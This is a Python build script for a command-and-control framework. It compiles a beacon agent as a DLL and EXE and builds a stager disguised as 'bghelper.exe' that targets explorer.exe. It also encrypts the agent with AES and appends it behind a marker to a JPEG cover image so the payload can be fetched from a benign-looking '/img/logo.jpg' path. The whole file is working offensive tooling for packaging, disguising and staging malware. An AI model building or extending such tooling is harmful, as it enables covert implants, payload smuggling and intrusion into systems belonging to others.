#!/usr/bin/env python3
"""Unified build helper for the C2 components.

Subcommands:
  agent   build agent.dll / agent.exe (optionally only one target)
  stager  build loader/exe_stager/builds/bghelper.exe
  image   encrypt a payload and append it to a JPEG cover image
  all     build agent (dll+exe), stager and staging image in one go
"""

import argparse
import base64
import json
import os
import shutil
import subprocess
import sys

ROOT = os.path.dirname(os.path.abspath(__file__))

DEFAULTS = {
    "HOST": "192.168.0.104",
    "PORT": "8443",
    "SECURE": "true",
    "PATH": "/img/logo.jpg",
    "TARGET": "explorer.exe",
    "MARKER": "<<PAYLOAD>>",
    "STAGE_DIR": os.path.join(ROOT, "server", "cmd", "staging"),
    "AGENT_DLL": os.path.join(ROOT, "beacon", "builds", "agents", "agent.dll"),
}


def run(cmd, cwd=ROOT):
    print("[*] " + " ".join(cmd))
    r = subprocess.run(cmd, cwd=cwd)
    if r.returncode != 0:
        raise SystemExit("command failed: %s (exit %d)" % (cmd[0], r.returncode))


def build_agent(host, port, target="both", name="agent"):
    script = os.path.join(ROOT, "beacon", "build_agent.py")
    cmd = [
        sys.executable, script, host, str(port),
        "--target", target,
        "--name", name,
    ]
    run(cmd)
    out_dir = os.path.join(ROOT, "beacon", "builds", "agents")
    if target == "both":
        paths = [os.path.join(out_dir, name + ".dll"), os.path.join(out_dir, name + ".exe")]
    else:
        paths = [os.path.join(out_dir, name + "." + target)]
    print("[+] agent built:")
    for p in paths:
        print("    " + p)
    return paths


def build_stager(host, port, secure="true", path="/img/logo.jpg",
                 target="explorer.exe", out="bghelper.exe",
                 marker="<<PAYLOAD>>", ua=None, config_only=False):
    script = os.path.join(ROOT, "loader", "exe_stager", "build.py")
    cmd = [
        sys.executable, script,
        "--host", host,
        "--port", str(port),
        "--secure", secure,
        "--path", path,
        "--target", target,
        "--out", out,
        "--marker", marker,
    ]
    if ua:
        cmd += ["--ua", ua]
    if config_only:
        cmd.append("--config-only")
    run(cmd)
    if not config_only:
        out_path = os.path.join(ROOT, "loader", "exe_stager", "builds", out)
        print("[+] stager built: " + out_path)
        return out_path
    return None


def generate_cover(path):
    try:
        from PIL import Image
    except ImportError:
        raise SystemExit(
            "cover image not found (%s) and Pillow is not installed; "
            "pass --cover <jpeg> or install Pillow" % path
        )
    w, h = 320, 240
    img = Image.new("RGB", (w, h))
    px = img.load()
    for y in range(h):
        for x in range(w):
            px[x, y] = (
                x * 255 // w,
                y * 255 // h,
                (x + y) * 255 // (w + h),
            )
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    img.save(path, format="JPEG", quality=85)
    print("[+] generated default cover: " + path)


def aes_cbc_encrypt(plaintext, key_size=32):
    key = os.urandom(key_size)
    iv = os.urandom(16)
    try:
        from cryptography.hazmat.primitives import padding
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

        padder = padding.PKCS7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        ciphertext = enc.update(padded) + enc.finalize()
    except ImportError:
        try:
            from Cryptodome.Cipher import AES
        except ImportError:
            raise SystemExit(
                "AES-CBC requires 'cryptography' or 'pycryptodome'; "
                "install one of them (pip install cryptography)"
            )
        pad_len = 16 - (len(plaintext) % 16)
        padded = plaintext + bytes([pad_len]) * pad_len
        ciphertext = AES.new(key, AES.MODE_CBC, iv).encrypt(padded)
    return key, iv, ciphertext


def build_image(payload, cover=None, out=None, stage_dir=None,
                marker="<<PAYLOAD>>"):
    if payload in ("agent.dll", "agent.exe"):
        payload = os.path.join(ROOT, "beacon", "builds", "agents", payload)
    elif not os.path.isabs(payload) and not os.path.exists(payload):
        candidate = os.path.join(ROOT, payload)
        if os.path.exists(candidate):
            payload = candidate
    payload = os.path.abspath(payload)
    if not os.path.isfile(payload):
        raise SystemExit("payload not found: " + payload)
    if os.path.getsize(payload) == 0:
        raise SystemExit("payload is empty: " + payload)

    default_stage_dir = DEFAULTS["STAGE_DIR"]
    if stage_dir is None and out is None:
        stage_dir = default_stage_dir
    if cover is None:
        cover = os.path.join(stage_dir or default_stage_dir, "cover.jpg")
    cover = os.path.abspath(cover)
    if not os.path.isfile(cover):
        generate_cover(cover)

    with open(payload, "rb") as f:
        plaintext = f.read()
    with open(cover, "rb") as f:
        cover_bytes = f.read()

    key, iv, ciphertext = aes_cbc_encrypt(plaintext, 32)
    payload_json = json.dumps({
        "key": base64.b64encode(key).decode("ascii"),
        "iv": base64.b64encode(iv).decode("ascii"),
        "blob": base64.b64encode(ciphertext).decode("ascii"),
    }, separators=(",", ":")).encode("utf-8")
    b64 = base64.b64encode(payload_json)

    marker_bytes = marker.encode("utf-8")
    image = cover_bytes + marker_bytes + b64

    written = []
    if stage_dir is not None:
        stage_dir = os.path.abspath(stage_dir)
        os.makedirs(stage_dir, exist_ok=True)
        stage_payload = os.path.join(stage_dir, "payload.bin")
        if os.path.abspath(stage_payload) != payload:
            shutil.copyfile(payload, stage_payload)
        stage_cover = os.path.join(stage_dir, "cover.jpg")
        if os.path.abspath(stage_cover) != cover:
            shutil.copyfile(cover, stage_cover)
        stage_out = os.path.join(stage_dir, "test.jpg")
        with open(stage_out, "wb") as f:
            f.write(image)
        written.append(stage_out)
        if out is not None:
            out_abs = os.path.abspath(out)
            if out_abs != os.path.abspath(stage_out):
                os.makedirs(os.path.dirname(out_abs) or ".", exist_ok=True)
                with open(out_abs, "wb") as f:
                    f.write(image)
                written.append(out_abs)
    else:
        out_abs = os.path.abspath(out)
        os.makedirs(os.path.dirname(out_abs) or ".", exist_ok=True)
        with open(out_abs, "wb") as f:
            f.write(image)
        written.append(out_abs)

    print("[+] image built: payload=%s (%d bytes), image=%d bytes, marker at %d"
          % (payload, len(plaintext), len(image), len(cover_bytes)))
    for p in written:
        print("    " + p)
    return written


def main():
    p = argparse.ArgumentParser(
        description="Build C2 components separately or all at once",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  python3 build.py agent --host 192.168.0.104 --port 8443 --target dll
  python3 build.py agent --host 192.168.0.104 --port 8443 --target both
  python3 build.py stager --host 192.168.0.104 --port 8443
  python3 build.py image --payload beacon/builds/agents/agent.dll
  python3 build.py image --payload agent.dll --out /tmp/stage.jpg
  python3 build.py all --host 192.168.0.104 --port 8443
""",
    )
    sub = p.add_subparsers(dest="command", required=True)

    pa = sub.add_parser("agent", help="build agent.dll and/or agent.exe")
    pa.add_argument("--host", default=DEFAULTS["HOST"], help="C2 host")
    pa.add_argument("--port", type=int, default=int(DEFAULTS["PORT"]), help="C2 port")
    pa.add_argument("--target", choices=["dll", "exe", "both"], default="both")
    pa.add_argument("--name", default="agent", help="output base name")

    ps = sub.add_parser("stager", help="build bghelper.exe stager")
    ps.add_argument("--host", default=DEFAULTS["HOST"], help="C2 host")
    ps.add_argument("--port", type=int, default=int(DEFAULTS["PORT"]), help="C2 port")
    ps.add_argument("--secure", choices=["true", "false"], default=DEFAULTS["SECURE"])
    ps.add_argument("--path", default=DEFAULTS["PATH"], help="staging endpoint path")
    ps.add_argument("--target", default=DEFAULTS["TARGET"], help="target process name")
    ps.add_argument("--out", default="bghelper.exe", help="output exe name")
    ps.add_argument("--marker", default=DEFAULTS["MARKER"], help="payload marker")
    ps.add_argument("--ua", default=None, help="custom User-Agent")
    ps.add_argument("--config-only", action="store_true",
                    help="only generate Utils/config.h")

    pi = sub.add_parser("image", help="encrypt payload and build staging JPEG")
    pi.add_argument("--payload", default=DEFAULTS["AGENT_DLL"],
                    help="payload file (default: beacon/builds/agents/agent.dll)")
    pi.add_argument("--cover", default=None,
                    help="JPEG cover (default: <stage-dir>/cover.jpg)")
    pi.add_argument("--out", default=None,
                    help="output image (default: <stage-dir>/test.jpg)")
    pi.add_argument("--stage-dir", default=None,
                    help="sync payload.bin/cover.jpg/test.jpg into this directory "
                         "(default when --out is omitted: server/cmd/staging)")
    pi.add_argument("--marker", default=DEFAULTS["MARKER"], help="payload marker")

    pall = sub.add_parser("all", help="build agent (dll+exe), stager and image")
    pall.add_argument("--host", default=DEFAULTS["HOST"])
    pall.add_argument("--port", type=int, default=int(DEFAULTS["PORT"]))
    pall.add_argument("--secure", choices=["true", "false"], default=DEFAULTS["SECURE"])
    pall.add_argument("--path", default=DEFAULTS["PATH"])
    pall.add_argument("--target", default=DEFAULTS["TARGET"])
    pall.add_argument("--out", default="bghelper.exe")

    a = p.parse_args()

    if a.command == "agent":
        build_agent(a.host, a.port, a.target, a.name)
    elif a.command == "stager":
        build_stager(a.host, a.port, a.secure, a.path, a.target, a.out,
                     a.marker, a.ua, a.config_only)
    elif a.command == "image":
        build_image(a.payload, a.cover, a.out, a.stage_dir, a.marker)
    elif a.command == "all":
        paths = build_agent(a.host, a.port, "both", "agent")
        build_stager(a.host, a.port, a.secure, a.path, a.target, a.out)
        dll = next((x for x in paths if x.endswith(".dll")), DEFAULTS["AGENT_DLL"])
        build_image(dll, None, None, DEFAULTS["STAGE_DIR"])


if __name__ == "__main__":
    raise SystemExit(main())
